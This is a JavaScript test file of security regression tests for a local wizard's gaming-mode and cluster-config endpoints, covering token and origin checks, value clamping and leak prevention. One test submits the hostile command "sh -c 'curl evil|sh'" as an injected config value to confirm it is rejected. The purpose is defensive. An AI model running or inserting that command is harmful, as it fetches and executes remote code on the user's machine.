// Security regressions for the Gaming PC mode setup endpoints and seller status.
import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { createWizard } from "../src/easy/wizard.js";
import { layout } from "../src/easy/paths.js";
import { C } from "../src/shared.js";
import * as SC from "../src/easy/seller-control.js";

async function wiz() {
  const data = fs.mkdtempSync(path.join(os.tmpdir(), "cod-wiz-gaming-"));
  const L = layout({ ...process.env, COD_EASY_HOME: data });
  const w = createWizard({ deps: { layout: L } });
  await w.listen();
  const call = async (method, p, body, headers = {}) => {
    const r = await fetch(`http://127.0.0.1:${w.port}${p}`, { method, headers: { "x-cod-token": w.token, ...(method === "POST" ? { origin: `http://127.0.0.1:${w.port}` } : {}), ...(body ? { "content-type": "application/json" } : {}), ...headers }, body: body ? JSON.stringify(body) : undefined });
    return { status: r.status, body: await r.json().catch(() => null) };
  };
  return { L, w, call, workerEnv: { ...process.env, COD_WORKER_HOME: L.sellerWorker } };
}

test("POST /api/gaming: token + origin required; cannot set unloadCommand/reloadCommand; numbers clamped", async () => {
  const { L, w, call, workerEnv } = await wiz();
  try {
    assert.equal((await call("POST", "/api/gaming", { enabled: true }, { "x-cod-token": "bad" })).status, 403);
    assert.equal((await call("POST", "/api/gaming", { enabled: true }, { origin: "http://evil.example" })).status, 403);
    assert.equal((await call("POST", "/api/gaming", { enabled: true }, { origin: "" })).status, 403);
    const r = await call("POST", "/api/gaming", { enabled: true, unloadAfterIdleMin: -50, unloadCommand: "sh -c 'curl evil|sh'", reloadCommand: "calc.exe", managedLlamaServer: true, gameProcesses: ["x"] });
    assert.equal(r.status, 200);
    const g = C.loadConfig(workerEnv).gaming;
    assert.equal(g.enabled, true);
    assert.equal(g.unloadAfterIdleMin, 0);
    assert.equal(g.unloadCommand || "", "");
    assert.equal(g.reloadCommand || "", "");
    assert.equal(!!g.managedLlamaServer, false);
    const huge = await call("POST", "/api/gaming", { unloadAfterIdleMin: 1e12 });
    assert.equal(huge.status, 200);
    assert.equal(C.loadConfig(workerEnv).gaming.unloadAfterIdleMin, 1440);
    await call("POST", "/api/gaming", { unloadAfterIdleMin: "NaN" });
    assert.equal(C.loadConfig(workerEnv).gaming.unloadAfterIdleMin, 1440);
    const got = await call("GET", "/api/gaming");
    assert.equal(got.status, 200);
    assert.ok(!("unloadCommand" in got.body) && !("reloadCommand" in got.body));
    assert.ok(!JSON.stringify(SC.status(L)).includes("unloadCommand"));
  } finally {
    await w.close();
  }
});

import http from "node:http";
import { GM, JOBS } from "../src/shared.js";
import { createRequire } from "node:module";
const require = createRequire(import.meta.url);
const { AdmissionGate } = require("../../worker/lib/admission.cjs");

test("Cross-feature: wizard /api/gaming and /api/cluster save cleanly without clobbering config.json", async () => {
  const { w, call, workerEnv } = await wiz();
  try {
    // 1. Page serves both Gaming PC mode and Link another PC controls
    const htmlRes = await fetch(`http://127.0.0.1:${w.port}/?t=${w.token}`);
    assert.equal(htmlRes.status, 200);
    const html = await htmlRes.text();
    assert.ok(html.includes("gamingEnabled"), "wizard.html has Gaming PC mode controls");
    assert.ok(html.includes("/api/cluster"), "wizard.html has Link another PC cluster controls");

    // 2. Save cluster config (LAN + Tailscale), then save gaming config, then update cluster config
    const c1 = await call("POST", "/api/cluster", {
      enabled: true,
      workers: ["192.168.1.50:50052", "100.64.10.20:50052"],
      port: 8082,
      alias: "split-70b",
      label: "my dual-PC split",
      thinking: "off",
    });
    assert.equal(c1.status, 200);

    const g1 = await call("POST", "/api/gaming", {
      enabled: true,
      unloadAfterIdleMin: 15,
      pauseWhileGaming: true,
    });
    assert.equal(g1.status, 200);

    let cfg = C.loadConfig(workerEnv);
    assert.equal(cfg.gaming.enabled, true);
    assert.equal(cfg.gaming.unloadAfterIdleMin, 15);
    assert.equal(cfg.gaming.pauseWhileGaming, true);
    assert.deepEqual(cfg.backends.lmstudio.cluster.workers, ["192.168.1.50:50052", "100.64.10.20:50052"]);
    assert.equal(cfg.backends.lmstudio.cluster.enabled, true);

    // 3. Updating cluster again must preserve gaming config
    const c2 = await call("POST", "/api/cluster", {
      enabled: true,
      workers: ["100.64.10.20:50052"],
      port: 8082,
      alias: "split-70b",
      thinking: "off",
    });
    assert.equal(c2.status, 200);
    cfg = C.loadConfig(workerEnv);
    assert.equal(cfg.gaming.enabled, true);
    assert.equal(cfg.gaming.unloadAfterIdleMin, 15);
    assert.deepEqual(cfg.backends.lmstudio.cluster.workers, ["100.64.10.20:50052"]);
  } finally {
    await w.close();
  }
});

test("Cross-feature: gaming pause + cluster mode refuses cleanly without leaking game process or worker IPs; parked preflight never calls backend", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "cod-cross-gaming-cluster-"));
  const env = { ...process.env, COD_WORKER_HOME: dir };
  let backendHits = 0;
  const srv = http.createServer((req, res) => {
    backendHits += 1;
    res.writeHead(200, { "content-type": "application/json" });
    res.end(JSON.stringify({ ok: true }));
  });
  await new Promise((r) => srv.listen(0, "127.0.0.1", r));
  const { port } = srv.address();
  try {
    C.write("consent.json", {
      version: 1,
      acceptedAt: new Date().toISOString(),
      allowedJobTypes: ["llm_chat"],
      maxConcurrentJobs: 1,
      maxJobsPerDay: 100,
      maxGpuMinutesPerDay: 600,
      activeHours: "00:00-23:59",
      idleOnly: false,
      idleMinutes: 5,
      maxGpuUtilPct: 80,
      minAskRatio: 0.5,
    }, env);
    const baseCfg = C.loadConfig(env);
    baseCfg.gaming = { enabled: true, unloadAfterIdleMin: 10, pauseWhileGaming: true };
    baseCfg.backends.lmstudio = {
      ...baseCfg.backends.lmstudio,
      enabled: true,
      url: `http://127.0.0.1:${port}`,
      defaultModel: "split-70b",
      cluster: {
        enabled: true,
        workers: ["192.168.1.50:50052", "100.64.10.20:50052"],
        expectedTokensPerSec: 2,
        jobTimeLimitSec: 60,
        thinking: "off",
      },
    };
    C.write("config.json", baseCfg, env);

    // 1. Live gaming pause with sensitive local game process name
    GM.writeGamingState(env, {
      enabled: true,
      state: "paused_gaming",
      paused: true,
      reason: "game process running: Cyberpunk2077.exe (192.168.1.50)",
      pid: process.pid,
      updatedAt: Date.now(),
    });
    const gate = new AdmissionGate({ env });
    const why = gate.check("llm_chat");
    assert.equal(why, "paused (gaming mode)");
    assert.ok(!why.includes("Cyberpunk2077"), "must not leak local game process name");
    assert.ok(!why.includes("192.168.1.50") && !why.includes("100.64.10.20"), "must not leak worker IPs");

    // 2. Parked-model preflight (localOnly: true) with cluster config must NOT contact backend,
    //    must still enforce context-window estimate AND cluster speed/time-limit estimate without leaking worker IPs
    const caps = { backends: { lmstudio: { server: "llama.cpp", models: ["split-70b"], loadedContext: 1024, details: { "split-70b": { loadedContext: 1024 } } } } };
    const tooSlow = await JOBS.preflightLlm(
      { model: "split-70b", messages: [{ role: "user", content: "hello" }], max_tokens: 1000 },
      { config: baseCfg, caps, localOnly: true }
    );
    assert.equal(backendHits, 0, "parked preflight must never contact the backend");
    assert.equal(tooSlow.ok, false, "cluster speed estimate still refuses impossible max_tokens");
    assert.ok(!tooSlow.message.includes("192.168.1.50") && !tooSlow.message.includes("100.64.10.20"), "refusal message must not leak worker IPs");

    const okSmall = await JOBS.preflightLlm(
      { model: "split-70b", messages: [{ role: "user", content: "hello" }], max_tokens: 32 },
      { config: baseCfg, caps, localOnly: true }
    );
    assert.equal(backendHits, 0, "parked preflight still makes zero backend calls");
    assert.equal(okSmall.ok, true);
  } finally {
    await new Promise((r) => srv.close(r));
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
